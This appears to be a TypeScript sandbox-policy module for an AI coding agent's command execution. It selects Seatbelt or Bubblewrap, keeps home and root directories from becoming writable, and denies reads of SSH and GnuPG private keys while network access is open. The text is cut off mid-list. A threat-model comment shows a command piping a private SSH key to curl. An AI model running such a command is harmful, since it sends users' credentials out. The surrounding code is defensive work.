/**
 * ACT-CLINEMM-COMMAND-SANDBOX-PRODUCTION-OPTIN-INTEGRATION01
 *
 * Sandbox policy module: opt-in discriminator, backend resolver, and
 * Wave-1 capability builder for the production command-execution seam.
 *
 * This module is the ONLY place where `CommandJobManager` reaches into
 * the sandbox abstraction. The rest of the executor stays agnostic.
 *
 * ===========================================================================
 * DEPENDENCY INJECTION (DI) SEAM
 * ===========================================================================
 *
 * Production default: `defaultSandboxBackendResolver` wraps
 * `getSandboxBackend` from `@cline/core`. The ClineMM-side selector
 * (`resolveExperimentalSandboxMode`) is now SECURE-BY-DEFAULT on
 * darwin hosts: unset / `""` / `"seatbelt"` all resolve to
 * `"seatbelt-experimental"`. The only recognized opt-out is the
 * explicit break-glass `CLINEMM_EXPERIMENTAL_SANDBOX=off`. See
 * `ACT-CLINEMM-SEATBELT-DEFAULT-ON01`.
 *
 * Tests inject a custom resolver to:
 *   - Force substrate-unavailable (returns undefined)
 *   - Inject a failing backend (prepare throws SandboxError)
 *   - Spy on what was prepared / how it was passed to the supervisor
 *
 * This keeps `CommandJobManager` decoupled from the abstraction's
 * internal availability probes and from Seatbelt-specific concepts
 * (sandbox-exec, SBPL, etc.). The constructor accepts the resolver
 * and the executor uses it opaquely.
 *
 * ===========================================================================
 * WAVE-1 CAPABILITY SCOPE
 * ===========================================================================
 *
 * `buildExperimentalReconCapability` builds the active workspace
 * capability (read+write grant for trusted workspace roots; nothing
 * wider):
 *
 *   readonlyRoots = []                       (workspace is NOT
 *                                              write-confined — see
 *                                              ACT-CLINEMM-SAFE-YOLO-
 *                                              WORKSPACE-WRITE01)
 *   writableRoots = workspace roots          (READ + WRITE under them)
 *   denyReadSubpaths = curated credential set when the Safe-YOLO
 *                                              network opt-in is
 *                                              active
 *   network = "deny" (default) | "allow" (opt-in)
 *   environment.mode = "sanitized"
 *   environment.allow = SAFE_ENVIRONMENT_BASELINE
 *
 * Reads are broadly allowed by the Seatbelt profile generator's
 * `(allow file-read*)` rule, then narrowed by `(deny file-read*
 * (subpath X))` for each entry in `denyReadSubpaths`. The workspace
 * does not appear in `denyReadSubpaths` (the dog's open directory is
 * always readable to the agent), and the credential deny list is
 * preserved independently so the network-open exfiltration guard is
 * not regressed by workspace-write enablement.
 */

import { createWriteStream, existsSync, mkdirSync, realpathSync } from "node:fs"
import { homedir } from "node:os"
import { isAbsolute, join, relative } from "node:path"
import {
	type CommandCapability,
	getSandboxBackend,
	SAFE_ENVIRONMENT_BASELINE,
	type SandboxBackend,
	type SandboxBackendDiagnosticObserver,
	type SandboxMode,
	setSeatbeltDiagnosticObserver,
} from "@cline/core"
import { resolveSessionDataDir } from "@cline/shared/storage"
import { resolveRealPath } from "./task-work-ledger/host-verification"

/**
 * DI seam: maps a {@link SandboxMode} to a backend instance.
 *
 * Returns `undefined` to signal "no backend applies" — the executor
 * MUST treat this as fail-closed (`spawn_failed` with a sandbox-
 * unavailable signal), NOT as a fallback to unsandboxed execution.
 *
 * This contract is identical to `getSandboxBackend` from `@cline/core`;
 * the wrapper exists so tests can inject a stub without coupling the
 * executor to the abstraction's internal probes.
 */
export type SandboxBackendResolver = (mode: SandboxMode) => Promise<SandboxBackend | undefined>

// ---------------------------------------------------------------------------
// ACT-CLINEMM-BACKGROUND-EXEC-SAME-SANDBOX-SIGNAL-REPAIR01:
//
// The TEMPORARY, DEFAULT_OFF, one-shot same-sandbox diagnostic gate
// (`CLINEMM_DIAG_SAME_SANDBOX_SIGNAL` /
// `CLINEMM_DIAG_SAME_SANDBOX_SIGNAL_COMMAND`) has been REMOVED.
//
// The production discriminator closed with
// `SELECT_SEATBELT_SIGNAL_REPAIR`, so the Seatbelt profile now carries
// `(allow signal (target same-sandbox))` UNCONDITIONALLY. There is no
// opt-in env var, no exact-command identity gate, and no one-shot budget
// left in the host policy seam. Nothing here is a product surface.
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// ACT-CLINEMM-SEATBELT-NETWORK-LIVE-DOWNSTREAM-RECON01:
// DEFAULT-OFF diagnostic JSONL writer for the Seatbelt backend.
//
// Gated on the env var `CLINEMM_CAPTURE_SANDBOX=1|true`. When unset
// (the DEFAULT), nothing is written and the Seatbelt backend's code
// path is byte-for-byte unchanged (the observer slot in the backend
// stays `undefined`, so all `safeInvokeObserver` calls are no-ops).
//
// The JSONL writer is installed ONCE at module load via a top-level
// conditional below. This is intentionally a module-local side effect
// (no public protocol) and is the ONLY place where
// `setSeatbeltDiagnosticObserver` is called.
//
// Output path: `$CLINE_DIR/data/sandbox-diag/<RUN_ID>.jsonl`, where
// `RUN_ID` is supplied via `CLINEMM_CAPTURE_SANDBOX_RUN_ID`; if that
// env var is unset, the writer falls back to a deterministic fallback
// of `default` + a process-start monotonic counter so multiple
// runs in one process do not collide. The fallback is best-effort
// and never throws — the env var is the operator-controlled knob.
//
// env.txt allowlist (see ACT §3.4.c): the writer never reads
// process.env outside its own three knobs (CLINEMM_CAPTURE_SANDBOX,
// CLINEMM_CAPTURE_SANDBOX_RUN_ID, CLINE_DIR). It never writes any
// credential-shaped value. The operator's downstream capture pack
// is responsible for collecting env.txt via a separate allowlist.
// ---------------------------------------------------------------------------

function isCaptureSandboxEnabled(): boolean {
	const v = process.env.CLINEMM_CAPTURE_SANDBOX
	return v === "1" || v === "true"
}

/**
 * Build the JSONL writer observer. The writer writes one JSON
 * object per line per seam; lines are appended, not buffered in
 * memory, so an OOM during long runs is impossible.
 *
 * Fail-open: if the JSONL file cannot be opened, the writer logs
 * via stderr (NOT stdout, NOT process.env) and continues with a
 * no-op observer. A diagnostic hook MUST NOT be a production
 * availability hazard.
 */
function buildSandboxDiagObserver(): SandboxBackendDiagnosticObserver | null {
	if (!isCaptureSandboxEnabled()) return null

	const clineDir = process.env.CLINE_DIR || join(homedir(), ".cline")
	const dataDir = join(clineDir, "data")
	const runId = process.env.CLINEMM_CAPTURE_SANDBOX_RUN_ID || `default-${process.pid}-${Date.now()}`
	const outputPath = join(dataDir, "sandbox-diag", `${runId}.jsonl`)

	let streamOk = false
	try {
		mkdirSync(join(dataDir, "sandbox-diag"), { recursive: true })
		const stream = createWriteStream(outputPath, { flags: "a" })

		// P0 (factory reviewer verdict 2026-08-30):
		// `createWriteStream()` reports MOST filesystem failures
		// asynchronously through the stream's `'error'` event.
		// Without an error listener, an `'error'` event becomes an
		// UNHANDLED EventEmitter error and TERMINATES THE PROCESS.
		// That directly violates the load-bearing contract that
		// "diagnostic failure != production availability failure".
		// We install a listener BEFORE any write happens. Once the
		// stream enters a failed state, `writeLine` permanently
		// degrades to a no-op (the `streamFailed` flag).
		let streamFailed = false
		stream.on("error", (err) => {
			streamFailed = true
			// Best-effort stderr log; do NOT re-throw (a process
			// crash from an unhandled stream error is the exact
			// failure mode we are guarding against).
			try {
				process.stderr.write(
					`[sandbox-diag] stream error on ${outputPath}: ${err instanceof Error ? err.message : String(err)}\n`,
				)
			} catch {
				// stderr write itself can fail. Swallow.
			}
		})
		streamOk = true

		// Correlation invariant: the same prepare() call produces
		// all three callbacks. We tag each line with a monotonic
		// prepare-counter (NOT a jobId; the production code does
		// not expose one into the backend). See ACT §3.4.b for
		// the explicit caveat that within a single prepare() call,
		// the three lines share `prepareCallId`.
		let prepareCallId = 0
		const writeLine = (event: string, payload: Record<string, unknown>) => {
			// Hard fail-open: any of these conditions degrades to
			// a no-op without throwing. The stream is owned by this
			// closure and never escapes, so we can safely mutate
			// `streamFailed` here.
			if (streamFailed) return
			try {
				if (stream.destroyed) {
					streamFailed = true
					return
				}
				stream.write(
					JSON.stringify({
						ts: new Date().toISOString(),
						runId,
						event,
						...payload,
					}) + "\n",
				)
			} catch {
				streamFailed = true
			}
		}
		const observer: SandboxBackendDiagnosticObserver = {
			onPrepareInput(input) {
				prepareCallId += 1
				writeLine("onPrepareInput", {
					prepareCallId,
					capabilityNetwork: input.capability.network,
					capabilityCwd: input.capability.cwd,
					commandExecutable: input.command.executable,
				})
			},
			onProfileWritten(info) {
				writeLine("onProfileWritten", {
					prepareCallId,
					profilePath: info.profilePath,
					sha256: info.sha256,
					networkRule: info.networkRule,
				})
			},
			onInvocationPrepared(info) {
				const argv = info.prepared.args
				// Sandbox-exec convention: args[0] === "-f",
				// args[1] === profilePath, args[2..] === original
				// child executable + args. Record these explicitly.
				writeLine("onInvocationPrepared", {
					prepareCallId,
					executable: info.prepared.executable,
					argv,
					profilePathFromArgv: argv[1] ?? null,
				})
			},
		}
		return observer
	} catch (err) {
		// Best-effort: log to stderr and return null so the
		// backend remains observer-free. A broken JSONL writer
		// MUST NOT take the backend down with it.
		try {
			process.stderr.write(
				`[sandbox-diag] failed to open ${outputPath}: ${err instanceof Error ? err.message : String(err)}\n`,
			)
		} catch {
			// stderr write itself can fail (rare). Swallow.
		}
		void streamOk
		return null
	}
}

// One-shot module-load install. Idempotent — calling
// `setSeatbeltDiagnosticObserver(null)` is a no-op if already null.
const _diagObserver = buildSandboxDiagObserver()
if (_diagObserver) {
	setSeatbeltDiagnosticObserver(_diagObserver)
}

/**
 * ACT-CLINEMM-SEATBELT-DEFAULT-ON01 — ClineMM VS Code Seatbelt selector.
 *
 * The recognized values of `CLINEMM_EXPERIMENTAL_SANDBOX`:
 *
 *   Darwin host:
 *
 *     unset / `""` / `"seatbelt"` → `"seatbelt-experimental"`
 *       (secure default; the legacy opt-in string is still honored as
 *       an explicit / synonymous declaration of the same intent)
 *
 *     `"off"`                     → `undefined`
 *       (deliberate break-glass — classic execution)
 *
 *     any other non-empty string  → THROWS `InvalidSandboxConfigurationError`
 *       (fail closed: a misspelled env var must NOT silently disable
 *       Seatbelt; the user gets a clear configuration error instead
 *       of a quietly-disarmed sandbox)
 *
 *   Non-darwin host:
 *
 *     unset / `""`                → `undefined`
 *       (classic execution — there is no Seatbelt substrate to default
 *       to)
 *
 *     `"off"`                     → `undefined`
 *       (classic execution — explicit break-glass)
 *
 *     `"seatbelt"`                → THROWS `InvalidSandboxConfigurationError`
 *       (fail closed: Seatbelt is not available on this substrate;
 *       silently falling back to classic execution would defeat the
 *       operator's explicit request for sandboxing)
 *
 *     any other non-empty string  → THROWS `InvalidSandboxConfigurationError`
 *       (fail closed for the same reason)
 *
 * `CLINE_SANDBOX` is intentionally NOT read here. It is a CLI-side
 * variable with no production reach into the VS Code extension or the
 * SDK it consumes (see
 * `.factory/acts/se-001-phase0-cline-sandbox-ownership-freeze.md`).
 * Mapping it to Seatbelt would create a false alias and a silent
 * escape hatch via `CLINE_SANDBOX=0`.
 */
export function resolveExperimentalSandboxMode(env: NodeJS.ProcessEnv = process.env): SandboxMode | undefined {
	const raw = env.CLINEMM_EXPERIMENTAL_SANDBOX

	// ACT-CLINEMM-AA-04-03-LINUX-BUBBLEWRAP-CONTAINMENT-BACKEND-01:
	// Linux Bubblewrap selector. EXPLICIT OPERATOR SELECTION ONLY: there
	// is NO secure-by-default here (unlike darwin's Seatbelt default-on),
	// because the Linux backend is not yet qualified for unattended use.
	// The value must be the exact token `bubblewrap`; every other
	// non-empty value is a configuration error (fail closed: a typo must
	// never silently disable a requested containment, nor switch one on).
	if (process.platform === "linux") {
		if (raw === undefined || raw === "" || raw === "off") {
			return undefined
		}
		if (raw === "bubblewrap") {
			return "bubblewrap-experimental"
		}
		throw new InvalidSandboxConfigurationError(
			`Invalid CLINEMM_EXPERIMENTAL_SANDBOX value for platform 'linux': ${JSON.stringify(raw)}. ` +
				`Recognized values on linux: unset, '' (empty), 'off' (classic), 'bubblewrap' (experimental Linux containment).`,
		)
	}

	if (process.platform !== "darwin") {
		if (raw === undefined || raw === "") {
			return undefined
		}
		if (raw === "off") {
			return undefined
		}
		throw new InvalidSandboxConfigurationError(
			`CLINEMM_EXPERIMENTAL_SANDBOX=${JSON.stringify(raw)} is not supported on platform '${process.platform}'. ` +
				`Seatbelt is darwin-only. Use 'off' or unset the variable to run in classic mode.`,
		)
	}

	// Darwin path.
	if (raw === "off") {
		return undefined
	}
	if (raw === undefined || raw === "" || raw === "seatbelt") {
		return "seatbelt-experimental"
	}
	throw new InvalidSandboxConfigurationError(
		`Invalid CLINEMM_EXPERIMENTAL_SANDBOX value: ${JSON.stringify(raw)}. ` +
			`Recognized values on darwin: unset, '' (empty), 'seatbelt', 'off'.`,
	)
}

/**
 * Thrown by {@link resolveExperimentalSandboxMode} when the env var
 * holds a value the selector cannot honor. Distinct error class so
 * upstream callers (the executor / command-job-manager) can
 * distinguish a configuration mistake from a substrate failure
 * (`SandboxError`) and from a runtime backend crash.
 *
 * ACT-CLINEMM-SEATBELT-DEFAULT-ON01 — fail closed on garbage
 * configuration. A typo must never silently disable Seatbelt.
 */
export class InvalidSandboxConfigurationError extends Error {
	override readonly name = "InvalidSandboxConfigurationError"
	constructor(message: string) {
		super(message)
	}
}

/**
 * ACT-CLINEMM-SAFE-YOLO-SEATBELT-NETWORK-OPEN01.
 *
 * Network-only opt-in knob. When `CLINEMM_SAFE_YOLO_NETWORK=allow` is
 * set AND Seatbelt is the active experimental sandbox mode, the
 * capability built by {@link buildExperimentalReconCapability} flips
 * `network` from `"deny"` to `"allow"`. The Seatbelt profile
 * generator already emits the semantically correct `(allow network*)`
 * rule for `network: "allow"`; this function ONLY selects which value
 * reaches the capability.
 *
 * Returns `"allow"` only when BOTH:
 *   1. `process.env.CLINEMM_SAFE_YOLO_NETWORK === "allow"` (exact).
 *   2. The active experimental mode is `"seatbelt-experimental"` AND
 *      the env opt-in is recognized (see {@link resolveExperimentalSandboxMode}).
 *
 * Any other value, unset var, or absent Seatbelt opt-in returns
 * `undefined` (no-op). Default behavior (`network: "deny"`) is
 * UNCHANGED when this function returns `undefined`.
 *
 * NOT a generic security opt-out: filesystem policy is unaffected.
 * NOT coupled to classic approval: autoApprove / YOLO are unaffected.
 */
export function resolveSafeYoloNetworkOptIn(): "allow" | undefined {
	if (process.env.CLINEMM_SAFE_YOLO_NETWORK !== "allow") {
		return undefined
	}
	if (resolveExperimentalSandboxMode() !== "seatbelt-experimental") {
		return undefined
	}
	return "allow"
}

/**
 * ACT-CLINEMM-SEATBELT-SSH-AGENT-AUTHORITY-IMPLEMENTATION01.
 *
 * ssh-agent authority opt-in knob. When `CLINEMM_SAFE_YOLO_SSH_AGENT=allow`
 * is set AND Seatbelt is the active experimental sandbox mode, the
 * capability built by {@link buildExperimentalReconCapability} sets
 * `sshAuthenticationAuthority.mode` to `"agent"` instead of the
 * default (omit / `"deny"`).
 *
 * Activation matrix (mirrors {@link resolveSafeYoloNetworkOptIn}):
 *
 *   | CLINEMM_SAFE_YOLO_SSH_AGENT | Seatbelt mode                | Result                       |
 *   | --------------------------- | ---------------------------- | ---------------------------- |
 *   | unset / anything-else       | any                          | undefined (no agent auth)    |
 *   | "allow" (exact)             | not seatbelt-experimental    | undefined (no agent auth)    |
 *   | "allow" (exact)             | seatbelt-experimental        | "agent" (ssh-agent auth ON)  |
 *
 * Returns `"agent"` only when BOTH:
 *   1. `process.env.CLINEMM_SAFE_YOLO_SSH_AGENT === "allow"` (exact).
 *   2. The active experimental mode is `"seatbelt-experimental"`.
 *
 * Returns `undefined` otherwise. Default behavior (no
 * `sshAuthenticationAuthority` field, treated as deny) is UNCHANGED.
 *
 * The backend resolves `process.env.SSH_AUTH_SOCK` directly from the
 * trusted parent env; this function only selects whether the
 * capability field is set. Single source of truth for the socket
 * path is OpenSSH's `SSH_AUTH_SOCK` (no divergence between the
 * profile path-literal authorization and the child env value).
 *
 * NOT a generic security opt-out: filesystem policy is unaffected.
 * NOT coupled to classic approval: autoApprove / YOLO are unaffected.
 */
export function resolveSafeYoloSshAgentOptIn(): "agent" | undefined {
	if (process.env.CLINEMM_SAFE_YOLO_SSH_AGENT !== "allow") {
		return undefined
	}
	if (resolveExperimentalSandboxMode() !== "seatbelt-experimental") {
		return undefined
	}
	return "agent"
}

/**
 * ACT-CLINEMM-SAFE-YOLO-WORKSPACE-WRITE01 — host-side workspace-root
 * safety filter.
 *
 * The bounded workspace-write repair grants recursive READ+WRITE
 * under whichever paths the host supplies as the active workspace
 * trust boundary. That grant is exact and unforgiving — a path
 * listed in `writableRoots` becomes a (subpath) allow in SBPL. There
 * is no Seatbelt primitive that says "writable but not too writable".
 *
 * This filter is the production safety guard against a user who
 * opens `$HOME`, `/Users`, or `/` as their VSCode workspace folder.
 * Such a state would otherwise transitively grant write authority
 * over the entire user data, all sibling /Users accounts, or the
 * whole filesystem respectively — far beyond the intended bounded-
 * project use case.
 *
 * Filter rules (defense-in-depth; explicit by design):
 *
 *   - empty array  passes through verbatim
 *               (empty-window back-compat path; the rebuild places
 *                nothing on writableRoots, which is the prior
 *                "read-only workspace" behavior)
 *   - "/"          DROPPED  (do not widen to the entire filesystem)
 *   - $HOME        DROPPED  (do not widen to user-personal data)
 *   - HOME parent  DROPPED  (parent is /Users/<u> which would also
 *                           be dangerously broad if interpreted as
 *                           a project root)
 *
 *   - everything else passes through as the canonical form. The
 *     builder sees the canonicalized workspace boundary the host
 *     supplied, minus the explicitly-rejected wildcards.
 *
 * ACT-CLINEMM-SAFE-YOLO-WORKSPACE-WRITE01-CORRECTION01:
 *
 * The dangerous-path check is performed AGAINST THE CANONICAL form
 * (`realpathSync`) of the candidate root and of HOME / HOME-parent.
 * A symlink whose target is HOME, a `..` alias that resolves to
 * HOME, or a symlink to `/` MUST all be rejected. Failure to
 * canonicalize was the original review-blocking defect (the
 * exact-string comparison passed `/some/symlink -> /Users/me` and
 * later Seatbelt widening would have granted write authority).
 *
 * `realpathSync` throws on a non-existent or unreadable path; we
 * fail closed (drop) on any throw. This catches
 * `/not/a/real/path`, symlinks with dangling targets, and any
 * other host that feeds garbage into `workspaceRoots`.
 *
 * The filter is canonical-path-match against HOME, not a substring
 * check — a CHILD of HOME (e.g. `$HOME/projects-foo`) is a valid
 * bounded project and PASSES THROUGH (canonicalized). Children of
 * the workspace parent (e.g. `/Users/me/other-project`) are also
 * canonicalized independently and survive.
 *
 * Tests pin this in `darwin-seatbelt-safe-yolo-workspace-write01
 * .c1-green.test.ts` (HOST-FILTER-*).
 */
export function filterWorkspaceRootsForWritable(workspaceRoots: readonly string[]): readonly string[] {
	if (workspaceRoots.length === 0) return []
	// Canonicalize the dangerous paths through realpath so symlink chains
	// and `..` segments that resolve to HOME, HOME-parent, or `/` cannot
	// sneak past an exact-string comparison (ACT-CLINEMM-SAFE-YOLO-
	// WORKSPACE-WRITE01-CORRECTION01). realpathSync throws if the path
	// does not exist; we treat any throw as "fail closed" and drop the
	// root.
	let canonicalHome = homedir()
	try {
		canonicalHome = realpathSync(canonicalHome)
	} catch {
		// HOME unreadable / non-canonicalizable: leave as-is, the
		// canonicalHome === homeParent comparison is still semantically
		// correct for this rare path (the host is misconfigured).
	}
	let canonicalHomeParent = canonicalHome.split("/").slice(0, -1).join("/") || "/"
	if (canonicalHomeParent === "") canonicalHomeParent = "/"
	const unsafeCanonical = new Set<string>(["/", canonicalHome, canonicalHomeParent])
	const out: string[] = []
	for (const root of workspaceRoots) {
		if (typeof root !== "string") continue
		const trimmed = root.trim()
		if (trimmed.length === 0) continue
		let canonical: string
		try {
			canonical = realpathSync(trimmed)
		} catch {
			// Path does not exist or is unreadable -- fail closed.
			continue
		}
		if (unsafeCanonical.has(canonical)) continue
		out.push(canonical)
	}
	return out
}

/**
 * ACT-CLINEMM-SAFE-YOLO-WORKSPACE-WRITE01 — host-side workspace-roots
 * resolver.
 *
 * Reads the active workspace folder paths from the hostbridge and
 * runs them through {@link filterWorkspaceRootsForWritable} to drop
 * `$HOME`, HOME parent, and `/`.
 *
 * Returns `[]` (empty) when:
 *   - the hostbridge is not initialized (e.g. unit-test contexts
 *     that build `VscodeSessionHost` directly without going through
 *     the real VS Code extension host). This preserves the prior
 *     "empty workspaceRoots = nothing writable except /dev/null"
 *     contract for those callers.
 *   - the host reports no open workspace folders.
 *
 * Tests pin this in
 * `darwin-seatbelt-safe-yolo-workspace-write01.c1-green.test.ts`
 * (HOST-FILTER-*) — the safety filter is the load-bearing test
 * target; the hostbridge call itself is exercised end-to-end by the
 * C2 / Phase-9 live dogfood evidence.
 */
export async function resolveActiveWorkspaceRootsForSandbox(): Promise<readonly string[]> {
	try {
		// Lazy import to keep @/hosts/host-provider out of the SDK
		// adapter's compile-time graph (CLI/JetBrains builds do not
		// link this module). On platforms where HostProvider is not
		// present, the catch block returns [].
		const mod = await import("@/hosts/host-provider")
		if (typeof mod.HostProvider?.isInitialized === "function" && !mod.HostProvider.isInitialized()) {
			return []
		}
		const workspaceClient = mod.HostProvider?.workspace
		if (!workspaceClient) return []
		const { paths } = await workspaceClient.getWorkspacePaths({})
		return filterWorkspaceRootsForWritable(paths ?? [])
	} catch {
		// HostProvider module not resolvable (CLI/JetBrains/test
		// contexts). Fall back to the prior empty-workspace contract.
		return []
	}
}

/**
 * ACT-CLINEMM-VP-03-C1-CONTINUATION-03 (W2.1) — THE COMPLETE WORKSPACE ROOT
 * POPULATION OF THIS ACTIVATION.
 *
 * WHY THIS IS A SEPARATE READ FROM `resolveActiveWorkspaceRootsForSandbox()`.
 * The sandbox read answers "which roots may a child WRITE", so it deliberately
 * drops `$HOME`, `$HOME`'s parent and `/`. A CONTAINMENT question cannot use that
 * answer: dropping a root from the security population would silently declare a
 * workspace-contained authorization store to be outside every workspace. The
 * security boundary must see EVERY root the editor has open.
 *
 * It is the SAME incumbent authority (`HostProvider.workspace.getWorkspacePaths`)
 * — not a second workspace registry — and it deliberately applies no filtering.
 *
 * ACT-CLINEMM-VP-03-C1-CONTINUATION-03-C1 (W1) — AN UNESTABLISHED POPULATION IS
 * NOT AN EMPTY ONE.
 *
 * The predecessor answered `[]` for an unavailable, uninitialized or throwing
 * host. That collapsed three materially different facts into one value:
 *
 *   ESTABLISHED_EMPTY_POPULATION      — the editor established that no folder is open
 *   UNESTABLISHED_POPULATION          — the authority is unavailable / not initialized
 *   FAILED_DISCOVERY                  — the discovery operation itself failed
 *
 * A caller that cannot tell them apart falls back to its own subject, and that
 * fallback is NOT conservative: it replaces the complete containment boundary with
 * the folder being verified, so a trust decision committed in another open folder
 * is then read as operator-owned. The result is therefore DISCRIMINATED, and the
 * consumer must treat `unestablished` as ABSENCE OF CONTAINMENT EVIDENCE — never
 * as "nothing is open".
 */
export type TWLCompleteWorkspaceRootPopulation =
	/** The authority answered: this IS the population, including an empty one. */
	| { readonly kind: "established"; readonly roots: readonly string[] }
	/** No population could be established; `reason` names why. */
	| { readonly kind: "unestablished"; readonly reason: string }

export async function resolveCompleteWorkspaceRootPopulation(): Promise<TWLCompleteWorkspaceRootPopulation> {
	try {
		const mod = await import("@/hosts/host-provider")
		if (typeof mod.HostProvider?.isInitialized === "function" && !mod.HostProvider.isInitialized()) {
			return { kind: "unestablished", reason: "the editor workspace-root authority is not initialized" }
		}
		const workspaceClient = mod.HostProvider?.workspace
		if (!workspaceClient) {
			return { kind: "unestablished", reason: "the editor workspace-root client is unavailable" }
		}
		const { paths } = await workspaceClient.getWorkspacePaths({})
		// ACT-CLINEMM-VP-03-C1-CONTINUATION-03-C2 (W4) — A RESPONSE OUTSIDE THE
		// INCUMBENT CONTRACT IS ABSENCE OF EVIDENCE, NOT AN EMPTY WORKSPACE.
		//
		// The predecessor destructured `paths` and substituted `[]` for anything
		// absent, so a malformed answer (`{}`, no `paths` collection) was read as
		// "the window has no folders open". The caller then fell back to the
		// folder being verified, and an operator store committed inside ANOTHER
		// open folder was no longer inside any "workspace" the resolver knew
		// about — so an external pack whose containment boundary was never
		// established was authorized and admitted. Reproduced at the production
		// startup seam by the `malformed` arm of the VP-03-C3 W0/W1 witness.
		//
		// The contract is therefore checked explicitly: only an actual array of
		// workspace-root answers establishes a population (including an empty
		// one). Every other shape is `unestablished`, which withholds the
		// external authority exactly like an unavailable authority does.
		if (!Array.isArray(paths)) {
			return {
				kind: "unestablished",
				reason: "the editor workspace-root authority answered outside its contract (no paths collection)",
			}
		}
		const roots = paths.filter(
			(candidate): candidate is string => typeof candidate === "string" && candidate.trim().length > 0,
		)
		return { kind: "established", roots }
	} catch (error) {
		return {
			kind: "unestablished",
			reason: `workspace-root discovery failed: ${error instanceof Error ? error.message : String(error)}`,
		}
	}
}

/**
 * ACT-CLINEMM-SAFE-YOLO-SENSITIVE-READ-CONFINEMENT01
 * ACT-CLINEMM-SAFE-YOLO-SENSITIVE-READ-CONFINEMENT01-CORRECTION01
 *
 * Network-open credential read guard: returns the curated set of
 * canonical paths that {@link buildExperimentalReconCapability} will
 * add to the capability's `denyReadSubpaths` field.
 *
 * ===========================================================================
 * CORRECTED INVARIANT (CORRECTION01)
 * ===========================================================================
 *
 * SAFE_YOLO_SENSITIVE_READ_GUARD_V1:
 *
 *   Seatbelt experimental + unrestricted network
 *     → CURATED_CREDENTIAL_SET_V1 read-denied
 *
 *   independent of:
 *     manual / safe-only / YOLO approval mode
 *     `hostAuthorization.mode`
 *     session override (none / all / ...)
 *
 * The previous prose labelled this a "YOLO-targeted guard" with a
 * threat model of "YOLO + unrestricted network → exfiltration". That
 * framing was the source of the SECURITY_SCOPE_MISMATCH the reviewer
 * raised in SRC01 closure: it suggested YOLO was load-bearing for
 * activation, when in fact the implementation (and the corrected
 * intent) is that the **dangerous capability — open network + readable
 * credentials — is what triggers the deny list**, regardless of
 * whether an approval dialog fired first.
 *
 * The architectural separation is preserved:
 *
 *   approval authorization  ≠  Seatbelt capability
 *
 * Whether the user has to click "approve" before running
 *
 *   cat ~/.ssh/id_ed25519 | curl ...
 *
 * does not remove the exfiltration capability. The deny list follows
 * the capability, not the authorization.
 *
 * ===========================================================================
 * CURATED CREDENTIAL SET V1 (Phase-2 freeze, do NOT exceed)
 * ===========================================================================
 *
 *   DENY:
 *     ~/.ssh/id_rsa
 *     ~/.ssh/id_ecdsa
 *     ~/.ssh/id_ecdsa_sk
 *     ~/.ssh/id_ed25519
 *     ~/.ssh/id_ed25519_sk
 *     ~/.ssh/id_mldsa44_ed25519    (OpenSSH 9.9+ post-quantum hybrid)
 *     ~/.gnupg/private-keys-v1.d/
 *
 *   KEEP_READABLE (NOT in deny list):
 *     ~/.ssh/config
 *     ~/.ssh/known_hosts
 *     ~/.ssh/known_hosts2
 *
 *   DEFER_AUTHENTICATED_DEV_CREDENTIALS (NOT in this list):
 *     ~/.aws/{credentials,config,cli/cache/}
 *     ~/.kube/config
 *     ~/.docker/config.json
 *     ~/.config/gh/hosts.yml
 *
 * Claim boundary (per reviewer, do NOT exceed): standard OpenSSH
 * private identities + GnuPG secret-key store only.
 *
 * ===========================================================================
 * EMISSION PATTERN
 * ===========================================================================
 *
 * Pattern: file-level `(subpath "<file>")` for each identity file,
 * directory-level `(subpath "<dir>")` for the GnuPG private-keys
 * directory. The Seatbelt profile generator emits the broad
 * `(allow file-read*)` first and then the targeted
 * `(deny file-read* (subpath X))` per entry. This avoids the
 * parent-deny/child-allow precedence hazard documented at
 * openai/codex#21081 (broader parent denies can shadow more-specific
 * descendant allows on macOS Seatbelt).
 *
 * ===========================================================================
 * NETWORK-DENY BRANCH
 * ===========================================================================
 *
 * When the Seatbelt experimental mode is active but the Safe-YOLO
 * network opt-in is NOT set (default-off posture), the deny list
 * returns `[]` -- the historical broad-read contract is preserved.
 * This is the expected behavior because the threat model requires
 * open network to make credential reads dangerous; under network-deny
 * Seatbelt, reads of credential files cannot reach an exfiltration
 * sink and the historical contract holds.
 *
 * Returns `[]` when the experimental Seatbelt mode is not active
 * (defensive -- preserves current behavior on Linux/Windows hosts
 * where the Wave-1 capability is never reached).
 */
export function resolveSafeYoloSensitiveReadDenials(): readonly string[]
export function resolveSafeYoloSensitiveReadDenials(opts: {
	/**
	 * ACT-CLINEMM-SETTINGS-SANDBOX-CAPABILITIES-IMPLEMENTATION01:
	 * Optional override for the network capability. When provided,
	 * the deny-list activation predicate consults the override
	 * instead of the env-only path. Used by the production builder
	 * to honour a Settings-driven network=allow without requiring
	 * the operator to set the env var.
	 */
	readonly networkOverride?: "allow" | undefined
}): readonly string[]
export function resolveSafeYoloSensitiveReadDenials(opts?: {
	readonly networkOverride?: "allow" | undefined
}): readonly string[] {
	// Network-open credential read guard (CORRECTION01).
	//
	// Activation predicate (the CORRECTED intent, not "YOLO-targeted"):
	//
	//   Seatbelt experimental mode active
	//     AND
	//   effective network capability is "allow"
	//     (override if supplied; otherwise the env var)
	//
	// Independent of `hostAuthorization.mode`, session override,
	// and the YOLO/approval path. The implementation has always had
	// this shape; CORRECTION01 only corrects the *documentation*
	// to match the implementation, which is the safer behavior.
	//
	// Threat model: "open network + readable credentials → exfiltration".
	// Without unrestricted network, credential reads cannot reach an
	// external sink and the historical broad-read contract holds.
	if (resolveExperimentalSandboxMode() !== "seatbelt-experimental") {
		return []
	}
	const effectiveNetwork =
		opts?.networkOverride !== undefined ? opts.networkOverride : resolveSafeYoloNetworkOptIn() === "allow" ? "allow" : "deny"
	if (effectiveNetwork !== "allow") {
		return []
	}
	const home = process.env.HOME
	if (!home) {
		return []
	}
	// realpathSync resolves the user's home through any symlinks (e.g.
	// /Users/me -> /Users/me). The seatbelt backend's
	// canonicalizeSandboxRoot also canonicalizes these before
	// emission, so this is defensive but not load-bearing.
	let canonicalHome: string
	try {
		// realpathSync is called synchronously here because
		// buildExperimentalReconCapability is itself synchronous
		// and the capability builder cannot await.
		canonicalHome = realpathSync(home)
	} catch {
		canonicalHome = home
	}
	const candidates = [
		`${canonicalHome}/.ssh/id_rsa`,
		`${canonicalHome}/.ssh/id_ecdsa`,
		`${canonicalHome}/.ssh/id_ecdsa_sk`,
		`${canonicalHome}/.ssh/id_ed25519`,
		`${canonicalHome}/.ssh/id_ed25519_sk`,
		`${canonicalHome}/.ssh/id_mldsa44_ed25519`,
